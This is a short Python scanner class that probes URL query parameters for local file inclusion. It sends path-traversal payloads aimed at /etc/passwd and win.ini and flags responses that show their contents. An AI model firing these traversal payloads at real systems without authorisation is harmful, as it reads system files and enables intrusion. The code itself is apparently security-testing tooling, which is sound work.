import requests


class LFIScanner:

    PAYLOADS = [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
    ]

    @classmethod
    def scan(cls, urls):

        findings = []

        for url in urls:

            if "=" not in url:
                continue

            for payload in cls.PAYLOADS:

                try:

                    test_url = (
                        url.split("=")[0]
                        + "="
                        + payload
                    )

                    response = requests.get(
                        test_url,
                        timeout=5
                    )

                    text = response.text.lower()

                    if (
                        "root:x:" in text
                        or
                        "[extensions]" in text
                    ):

                        findings.append(
                            {
                                "title":
                                    "Possible LFI",

                                "severity":
                                    "High",

                                "description":
                                    f"LFI detected at {test_url}",

                                "url":
                                    test_url
                            }
                        )

                except Exception:
                    pass

        return findings